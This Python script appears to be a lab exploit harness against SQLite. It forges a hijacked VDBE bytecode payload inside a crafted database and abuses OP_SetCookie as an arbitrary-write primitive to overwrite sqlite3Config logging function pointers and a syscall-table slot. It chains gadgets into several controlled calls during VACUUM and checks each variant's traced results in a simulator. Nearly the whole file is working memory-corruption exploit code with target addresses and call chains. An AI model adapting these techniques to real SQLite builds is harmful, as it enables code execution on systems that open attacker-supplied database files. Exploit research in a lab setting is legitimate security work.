#!/usr/bin/env python3
"""exp_xsc.py - xlog-sqllog-chain-lab lab demo: MORE THAN ONE 4-argument
xSqllog call with DIFFERENT targets in ONE VACUUM.

Montage = agents/sqllog-lab (dynamic 901-byte payload in the aOp of the
hijacked Vdbe of ty_idx, entry pc=4; slots 0..7 = OP_Goto(8); slot 8 = pivot
OP_SetCookie P1=2 P2=301 -> MemPage.aData low32 = T-36; then one SetCookie per
dword at T + 4*P2; SQL text written by SetCookie in nb_sql_text; OP_SqlExec
(sqlite3_exec on the VACUUM connection); OP_Halt).

T = &sqlite3Config.xLog (lab 0x534598, non-PIE).  With -DSQLITE_ENABLE_SQLLOG
the window is: T+0x00 xLog, T+0x08 pLogArg, T+0x10 xSqllog, T+0x18 pSqllogArg.

Variants (all in one VACUUM main INTO, READONLY):
  X1     (22 slots = 11 dwords, exact lab budget): xSqllog = S(T=unixclose);
         pSqllogArg = A0 (fake unixFile: [A0+0x68]=src, [A0+0x58]=&xSqllog);
         aSyscall.munmap slot = F (write-8 thunk).  SQL "SELECT 1;SELECT 2".
         call 1 (stmt 1): T(A0, db, z1, 1) -> F(src, &xSqllog) =>
                          xSqllog := S(target2)  (8-byte write of [src+8])
         call 2 (stmt 2): target2(A0, db, z2, 1)   <- DIFFERENT target, 2nd z
  X1f    (23 slots, slot 21 = OP_SqlExec): X1 + [A0+0x18]=0xffffffff (skips
         the close(0) path of unixClose).
  X1ctrl (control, no rewrite): same as X1 but [src+8] not written (0) =>
         xSqllog := 0; call 2 is skipped (only 1 xSqllog call).
  D1     (22 slots = 11 dwords): dispatcher A route (ImageIO _Launch replica):
         xSqllog = S(dispA); pSqllogArg = A0; [A0+0x10]=F(write8);
         [A0+0x18]=src; [A0+0x20]=&xSqllog; [src+8]=S(target2).
         call 1: dispA(A0,db,z1,1) -> F(src, &xSqllog) => xSqllog := S(target2)
         call 2: target2(A0, db, z2, 1).
"""
import argparse, os, re, shutil, subprocess, sys
import common, gen_ff
import mkprog
from mkprog import op, check_framing

MARK_ARG = 0x1122334455667788
SQL2 = 'SELECT 1;SELECT 2'


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def check_budget(ndw, ntext):
    slots = 8 + 1 + ndw + ntext + 2
    return slots, slots <= 22


def make_prog(pa, writes, sql_text=None, halt_rc=0, halt_p2=0):
    """writes: list of (addr, dword).  sql_text: str or None."""
    T = pa['xlog']
    ops = [op('Goto', p2=8) for _ in range(8)]
    ops.append(op('SetCookie', p1=2, p2=301, p3=bswap32((T - 36) & 0xffffffff)))
    for (D, val) in writes:
        assert (D - T) % 4 == 0, (hex(D), hex(T))
        idx = (D - T) // 4
        assert -0x80000000 <= idx <= 0x7fffffff, (hex(D), idx)
        ops.append(op('SetCookie', p1=2, p2=idx, p3=bswap32(val)))
    ntext = 0
    if sql_text is not None:
        buf = pa['sql_text']
        sb = sql_text.encode('ascii') + b'\x00'
        n4 = (len(sb) + 3) // 4
        ntext = n4
        sb = sb.ljust(n4 * 4, b'\x00')
        for k in range(n4):
            D = buf + 4 * k
            assert (D - T) % 4 == 0
            p2 = (D - T) // 4
            w = int.from_bytes(sb[4 * k:4 * k + 4], 'little')
            ops.append(op('SetCookie', p1=2, p2=p2, p3=bswap32(w)))
        ops.append(op('SqlExec', p1=0, p2=0, p3=0, p4type=-1, p4=buf))
    ops.append(op('Halt', p1=halt_rc, p2=halt_p2))
    return mkprog.make_payload(ops), len(writes), ntext


def run(tag, writes, sql_text=SQL2, halt_rc=0, halt_p2=0, quiet=False, extra_env=None):
    pa = common.probe()
    pay, ndw, ntext = make_prog(pa, writes, sql_text, halt_rc=halt_rc, halt_p2=halt_p2)
    slots, okb = check_budget(ndw, ntext)
    ok, est, out = check_framing(pay)
    src = os.path.join(common.WORK, 'src_%s.db' % tag)
    db = os.path.join(common.WORK, '%s.db' % tag)
    outdb = os.path.join(common.WORK, 'o%s.db' % tag)
    ddir = os.path.join(common.WORK, 'dump_%s' % tag)
    if os.path.isdir(ddir):
        shutil.rmtree(ddir)
    common.gen_pw.build(src, pay, 42, 1016, None)
    gen_ff.build(src, db, [])
    env = dict(os.environ, NB_SQLLOG_TRACE='1', NB_SETCOOKIE='1', NB_FTSTAB='1',
               NB_JOP_TRACE='1', NB_JOP_MAX='4')
    if extra_env:
        env.update({k: str(v) for k, v in extra_env.items()})
    p = subprocess.run([common.SIM, 'run', db, outdb], capture_output=True, text=True,
                       env=env, timeout=180)
    open(os.path.join(common.HERE, 'logs', '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(common.HERE, 'logs', '%s.out' % tag), 'w').write(p.stdout)
    if not quiet:
        print('# %s: slots=%d/22 dwords=%d text=%d framing=%s est=%d exit=%d'
              % (tag, slots, ndw, ntext, ok, est, p.returncode))
        keys = ('NBSQL_TRACE', 'NBXSC_', 'NBSEGV ')
        for l in (p.stdout + '\n' + p.stderr).splitlines():
            if any(k in l for k in keys):
                print(' ', l[:260])
    return p, pa, ok, slots, okb, ndw


def parse(tag):
    err = open(os.path.join(common.HERE, 'logs', '%s.err' % tag)).read()
    out = open(os.path.join(common.HERE, 'logs', '%s.out' % tag)).read()
    txt = out + '\n' + err
    d = {}
    d['txt'] = txt
    d['trace'] = re.findall(r'^NBSQL_TRACE .*$', txt, re.M)
    d['hooks'] = re.findall(r'^NBSQL_HOOK .*$', txt, re.M)
    d['t2'] = re.findall(r'^NBXSC_TARGET2 .*$', txt, re.M)
    d['write8'] = re.findall(r'^NBXSC_WRITE8 .*$', txt, re.M)
    d['unixclose'] = re.findall(r'^NBXSC_UNIXCLOSE T .*$', txt, re.M)
    d['dispa'] = re.findall(r'^NBXSC_DISPA .*$', txt, re.M)
    d['call'] = re.findall(r'^NBXSC_CALL .*$', txt, re.M)
    d['summary'] = [l for l in txt.splitlines() if l.startswith('NBXSC_SUMMARY(segv)')]
    d['segv'] = 'NBSEGV ' in txt
    return d


# ------------------------------------------------------------------ variants
def writes_X1(pa, skip_close=False):
    """xSqllog = S(unixclose); call 1 rewrites xSqllog := S(target2)."""
    w = [
        (pa['xsqllog'], pa['unixclose']),   # xSqllog = S(T)
        (pa['psqllogarg'], pa['a0']),       # pSqllogArg = A0
        (pa['a0'] + 0x68, pa['src']),       # arg0 = &src
        (pa['a0'] + 0x58, pa['xsqllog']),   # arg1 = &xSqllog (write-8 dst)
        (pa['src'] + 8, pa['target2']),     # [src+8] = S(target2) new xSqllog
        (pa['munmapslot'], pa['write8']),   # aSyscall.munmap <- F (write-8)
    ]
    if skip_close:
        w.insert(0, (pa['a0'] + 0x18, 0xffffffff))
    return w


def writes_X1ctrl(pa):
    """Same as X1 but without [src+8]=target2: xSqllog := 0 -> call 2 gone."""
    return [x for x in writes_X1(pa) if x[0] != pa['src'] + 8]


def writes_D1(pa):
    """Dispatcher A replica: xSqllog = S(dispA); call 1 -> F(src,&xSqllog)."""
    return [
        (pa['xsqllog'], pa['dispa']),       # xSqllog = S(dispA)
        (pa['psqllogarg'], pa['a0']),       # pSqllogArg = A0
        (pa['a0'] + 0x10, pa['write8']),    # [A0+0x10] = S(F8)
        (pa['a0'] + 0x18, pa['src']),       # [A0+0x18] = X0 = &src
        (pa['a0'] + 0x20, pa['xsqllog']),   # [A0+0x20] = X1 = &xSqllog
        (pa['src'] + 8, pa['target2']),     # [src+8] = S(target2)
    ]


def verdict_X1(pa, tag, expect_calls=2):
    d = parse(tag)
    summ = d['summary'][-1] if d['summary'] else ''
    ok = len(d['trace']) == expect_calls and len(d['unixclose']) == 1 and len(d['write8']) == 1
    if expect_calls == 2:
        ok = ok and ('dst=0x%016x old=0x%016x new=0x%016x' % (pa['xsqllog'], pa['unixclose'], pa['target2'])) in d['write8'][0].lower()
        ok = ok and len(d['t2']) == 1
        ok = ok and ('X0=0x%016x' % pa['a0']) in d['t2'][0] and 'x3=1' in d['t2'][0]
        ok = ok and 'sql=-- SELECT 2' in d['t2'][0]
        ok = ok and ('target2=1 target2_x0=0x%016x target2_x3=1' % pa['a0']) in summ
        ok = ok and 'unixclose=1 write8=1' in summ and 'a0_zero=1' in summ
        ok = ok and 'xSqllog=0x%x' % pa['target2'] in d['trace'][1]
    else:  # control: xSqllog := 0 -> hook skipped, only the unixclose call
        ok = ok and ('dst=0x%016x old=0x%016x new=0x0000000000000000' % (pa['xsqllog'], pa['unixclose'])) in d['write8'][0].lower()
        ok = ok and len(d['t2']) == 0
        ok = ok and 'target2=0' in summ and 'unixclose=1 write8=1' in summ
    return ok, d


def verdict_D1(pa, tag):
    d = parse(tag)
    summ = d['summary'][-1] if d['summary'] else ''
    ok = len(d['trace']) == 2 and len(d['dispa']) == 1 and len(d['write8']) == 1
    ok = ok and ('fn=0x%016x a0=0x%016x a1=0x%016x' % (pa['write8'], pa['src'], pa['xsqllog'])) in d['dispa'][0]
    ok = ok and ('dst=0x%016x old=0x%016x new=0x%016x' % (pa['xsqllog'], pa['dispa'], pa['target2'])) in d['write8'][0].lower()
    ok = ok and len(d['t2']) == 1 and ('X0=0x%016x' % pa['a0']) in d['t2'][0] and 'sql=-- SELECT 2' in d['t2'][0]
    ok = ok and ('dispa=1 unixclose=0 write8=1' in summ) and ('target2=1 target2_x0=0x%016x target2_x3=1' % pa['a0']) in summ
    ok = ok and 'dispa_ok=1' in summ
    ok = ok and 'xSqllog=0x%x' % pa['target2'] in d['trace'][1]
    return ok, d


def writes_X2(pa):
    """pSqllogArg rewrite: call 1 sets pSqllogArg := A0b (= T-0x50, a fake
    unixFile overlapping the sqlite3Config window); call 2 is T(A0b):
      arg0 = [A0b+0x68] = [psqllogarg] = A0b, arg1 = [A0b+0x58] = [plogarg]
      = &nb_write_target2  ->  F(A0b, &nb_write_target2) = 2nd 8-byte write."""
    T = pa['xlog']
    a0b = T - 0x50
    return [
        (pa['xsqllog'], pa['unixclose']),       # xSqllog = S(T)
        (pa['psqllogarg'], pa['a0']),           # pSqllogArg = A0
        (pa['a0'] + 0x68, pa['src']),           # arg0 = &src
        (pa['a0'] + 0x58, pa['psqllogarg']),    # arg1 = &pSqllogArg
        (pa['src'] + 8, a0b),                   # [src+8] = A0b (new pSqllogArg)
        (pa['plogarg'], pa['write_target2']),   # [T+0x08] = &nb_write_target2
        (pa['munmapslot'], pa['write8']),       # aSyscall.munmap <- F
    ]


def verdict_X2(pa, tag):
    T = pa['xlog']; a0b = T - 0x50
    d = parse(tag)
    summ = d['summary'][-1] if d['summary'] else ''
    ok = len(d['trace']) == 2 and len(d['unixclose']) == 2 and len(d['write8']) == 2
    ok = ok and ('pArg=0x%x' % pa['a0']) in d['trace'][0] and ('pArg=0x%x' % a0b) in d['trace'][1]
    ok = ok and ('pFile=0x%016x' % pa['a0']) in d['unixclose'][0] and ('pFile=0x%016x' % a0b) in d['unixclose'][1]
    ok = ok and ('dst=0x%016x old=0x%016x new=0x%016x' % (pa['psqllogarg'], pa['a0'], a0b)) in d['write8'][0].lower()
    ok = ok and ('dst=0x%016x old=0x%016x' % (pa['write_target2'], 0x0BADF00DCAFE1234)) in d['write8'][1].lower()
    ok = ok and len(d['call']) == 2
    ok = ok and all(('slot(munmap)@0x%x=0x%016x' % (pa['munmapslot'], pa['write8'])) in l for l in d['call'])
    ok = ok and ('arg0=0x%016x arg1=0x%016x' % (pa['src'], pa['psqllogarg'])) in d['call'][0]
    ok = ok and ('arg0=0x%016x arg1=0x%016x' % (a0b, pa['write_target2'])) in d['call'][1]
    ok = ok and 'unixclose=2 write8=2' in summ and ('write_target2=0x%016x' % 0x0BADF00DCAFE1234) not in summ
    return ok, d


def cmd_X1(tag='X1', skip_close=False, quiet=False):
    pa = common.probe()
    w = writes_X1(pa, skip_close=skip_close)
    p, pa, okfr, slots, okb, nw = run(tag, w, SQL2, quiet=quiet)
    good, d = verdict_X1(pa, tag, 2)
    print('%-8s calls=%d unixclose=%d write8=%d target2=%d framing=%s slots=%d/%s %s'
          % (tag, len(d['trace']), len(d['unixclose']), len(d['write8']), len(d['t2']),
             okfr, slots, 'OK' if okb else 'OVER', 'PASS' if good else 'FAIL'))
    if not quiet:
        for l in d['trace'] + d['unixclose'] + d['write8'] + d['t2']:
            print('   ', l[:230])
        print('   ', d['summary'][-1] if d['summary'] else '(no summary)')
    return good, d


def cmd_X1ctrl(tag='X1ctrl', quiet=False):
    pa = common.probe()
    w = writes_X1ctrl(pa)
    p, pa, okfr, slots, okb, nw = run(tag, w, SQL2, quiet=quiet)
    good, d = verdict_X1(pa, tag, 1)
    print('%-8s calls=%d unixclose=%d write8=%d target2=%d framing=%s slots=%d/%s %s'
          % (tag, len(d['trace']), len(d['unixclose']), len(d['write8']), len(d['t2']),
             okfr, slots, 'OK' if okb else 'OVER', 'PASS' if good else 'FAIL'))
    if not quiet:
        for l in d['trace'] + d['unixclose'] + d['write8'] + d['t2']:
            print('   ', l[:230])
        print('   ', d['summary'][-1] if d['summary'] else '(no summary)')
    return good, d


def cmd_D1(tag='D1', quiet=False):
    pa = common.probe()
    w = writes_D1(pa)
    p, pa, okfr, slots, okb, nw = run(tag, w, SQL2, quiet=quiet)
    good, d = verdict_D1(pa, tag)
    print('%-8s calls=%d dispa=%d write8=%d target2=%d framing=%s slots=%d/%s %s'
          % (tag, len(d['trace']), len(d['dispa']), len(d['write8']), len(d['t2']),
             okfr, slots, 'OK' if okb else 'OVER', 'PASS' if good else 'FAIL'))
    if not quiet:
        for l in d['trace'] + d['dispa'] + d['write8'] + d['t2']:
            print('   ', l[:230])
        print('   ', d['summary'][-1] if d['summary'] else '(no summary)')
    return good, d


def cmd_X2(tag='X2', quiet=False):
    pa = common.probe()
    w = writes_X2(pa)
    p, pa, okfr, slots, okb, nw = run(tag, w, SQL2, quiet=quiet)
    good, d = verdict_X2(pa, tag)
    print('%-8s calls=%d unixclose=%d write8=%d target2=%d framing=%s slots=%d/%s %s'
          % (tag, len(d['trace']), len(d['unixclose']), len(d['write8']), len(d['t2']),
             okfr, slots, 'OK' if okb else 'OVER', 'PASS' if good else 'FAIL'))
    if not quiet:
        for l in d['trace'] + d['unixclose'] + d['write8'] + d['t2']:
            print('   ', l[:230])
        print('   ', d['summary'][-1] if d['summary'] else '(no summary)')
    return good, d


def repeat(which, n):
    pa = common.probe()
    good = 0
    for i in range(n):
        tag = '%s_r%02d' % (which, i)
        if which == 'X1':
            w = writes_X1(pa)
            p, pa2, okfr, slots, okb, nw = run(tag, w, SQL2, quiet=True)
            g, d = verdict_X1(pa2, tag, 2)
        elif which == 'X1f':
            w = writes_X1(pa, skip_close=True)
            p, pa2, okfr, slots, okb, nw = run(tag, w, SQL2, quiet=True)
            g, d = verdict_X1(pa2, tag, 2)
        elif which == 'D1':
            w = writes_D1(pa)
            p, pa2, okfr, slots, okb, nw = run(tag, w, SQL2, quiet=True)
            g, d = verdict_D1(pa2, tag)
        elif which == 'X2':
            w = writes_X2(pa)
            p, pa2, okfr, slots, okb, nw = run(tag, w, SQL2, quiet=True)
            g, d = verdict_X2(pa2, tag)
        else:
            raise SystemExit('bad repeat ' + which)
        good += 1 if g else 0
    print('REPEAT %s: %d/%d PASS' % (which, good, n))
    return good == n



def cmd_calls(nmax=4):
    """N statements in one OP_SqlExec: how many xSqllog calls, text/slots cost."""
    pa = common.probe()
    ok = True
    for n in range(1, nmax + 1):
        sql = ';'.join('SELECT %d' % (i + 1) for i in range(n))
        w = [(pa['xsqllog'], pa['target']), (pa['psqllogarg'], MARK_ARG)]
        tag = 'c%d' % n
        p, pa2, okfr, slots, okb, nw = run(tag, w, sql, quiet=True)
        d = parse(tag)
        good = (len(d['hooks']) == n and okfr and okb
                and all('iStmt=1' in l for l in d['hooks']))
        ok &= good
        print('N=%d len=%2d dwords_text=%d slots=%2d/22 calls=%d %s'
              % (n, len(sql), (len(sql) + 4) // 4, slots, len(d['hooks']), 'PASS' if good else 'FAIL'))
        for l in d['hooks']:
            print('     ', l[:150])
    return ok



def writes_M1(pa):
    """Mixed xSqllog + xLog in one VACUUM (20 slots): 1 SELECT -> 1 xSqllog
    call (lab logger); Halt p1=11 p2=2 -> 2 sqlite3_log -> gadget(p=T+0x10) ->
    target2(x0=0x0BADC0DE).   (gadget reads fn=[p+0x18]=[T+0x28]=xtest and
    x0=[p+0x20]=[T+0x30]=blocal because of the -DSQLITE_ENABLE_SQLLOG layout.)"""
    T = pa['xlog']
    return [
        (pa['xsqllog'], pa['target']),    # xSqllog = lab SQL logger
        (pa['psqllogarg'], MARK_ARG),     # pSqllogArg = 0x55667788
        (pa['xtest'], pa['target2']),     # gadget fn   ([T+0x20])
        (pa['blocal'], 0x0BADC0DE),       # gadget x0   ([T+0x28])
        (pa['plogarg'], T + 0x10),        # pLogArg = T+0x10 (p: fn=[T+0x28]=xtest, x0=[T+0x30]=blocal)
        (T + 0x00, pa['gadget']),         # xLog = S(G)  (last)
    ]


def cmd_M1(tag='M1', quiet=False):
    pa = common.probe()
    w = writes_M1(pa)
    p, pa, okfr, slots, okb, nw = run(tag, w, 'SELECT 1', halt_rc=11, halt_p2=2, quiet=quiet)
    d = parse(tag)
    summ = d['summary'][-1] if d['summary'] else ''
    good = (len(d['hooks']) == 1 and 'sql=-- SELECT 1' in d['hooks'][0]
            and len(d['t2']) == 2 and all('x0=0x000000000badc0de' in l.lower() for l in d['t2'])
            and 'sqllog=1' in summ and ('target2=%d' % len(d['t2'])) in summ and 'unixclose=0' in summ)
    print('%-8s sqllog_calls=%d target2=%d framing=%s slots=%d/%s %s'
          % (tag, len(d['hooks']), len(d['t2']), okfr, slots, 'OK' if okb else 'OVER', 'PASS' if good else 'FAIL'))
    if not quiet:
        for l in d['hooks'] + d['t2']:
            print('   ', l[:230])
        print('   ', summ)
    return good, d


def sqlprobe(sql, tag='sp'):
    """Exploratory: default hook target (nb_sqllog_target), count hook calls."""
    pa = common.probe()
    w = [(pa['xsqllog'], pa['target']), (pa['psqllogarg'], MARK_ARG)]
    p, pa, okfr, slots, okb, nw = run(tag, w, sql, quiet=True)
    d = parse(tag)
    print('SQL %-32r slots=%-2d calls=%d t2=%d %s' % (sql, slots, len(d['hooks']), len(d['t2']),
          'OVER' if not okb else ''))
    for l in d['hooks']:
        print('   ', l[:200])
    return d


if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    ap.add_argument('what', nargs='?', default='all',
                    choices=['all', 'X1', 'X1f', 'X1ctrl', 'D1', 'X2', 'M1', 'calls', 'repX1', 'repX1f', 'repD1', 'repX2', 'sqlprobe'])
    ap.add_argument('--sql', default=None)
    a = ap.parse_args()
    if a.what == 'sqlprobe':
        sqlprobe(a.sql or SQL2)
        sys.exit(0)
    if a.what == 'M1':
        sys.exit(0 if cmd_M1('M1')[0] else 1)
    if a.what == 'calls':
        sys.exit(0 if cmd_calls() else 1)
    if a.what == 'X1':
        sys.exit(0 if cmd_X1('X1')[0] else 1)
    if a.what == 'X1f':
        sys.exit(0 if cmd_X1('X1f', skip_close=True)[0] else 1)
    if a.what == 'X1ctrl':
        sys.exit(0 if cmd_X1ctrl('X1ctrl')[0] else 1)
    if a.what == 'D1':
        sys.exit(0 if cmd_D1('D1')[0] else 1)
    if a.what == 'X2':
        sys.exit(0 if cmd_X2('X2')[0] else 1)
    if a.what == 'repX1':
        sys.exit(0 if repeat('X1', 12) else 1)
    if a.what == 'repX1f':
        sys.exit(0 if repeat('X1f', 12) else 1)
    if a.what == 'repD1':
        sys.exit(0 if repeat('D1', 12) else 1)
    if a.what == 'repX2':
        sys.exit(0 if repeat('X2', 12) else 1)
    ok = True
    ok &= cmd_X1('X1')[0]
    ok &= cmd_X1('X1f', skip_close=True)[0]
    ok &= cmd_X1ctrl('X1ctrl')[0]
    ok &= cmd_D1('D1')[0]
    ok &= cmd_X2('X2')[0]
    ok &= cmd_M1('M1')[0]
    ok &= cmd_calls()
    ok &= repeat('X1', 12)
    ok &= repeat('X1f', 12)
    ok &= repeat('D1', 12)
    ok &= repeat('X2', 12)
    print('ALL %s' % ('PASS' if ok else 'FAIL'))
    sys.exit(0 if ok else 1)
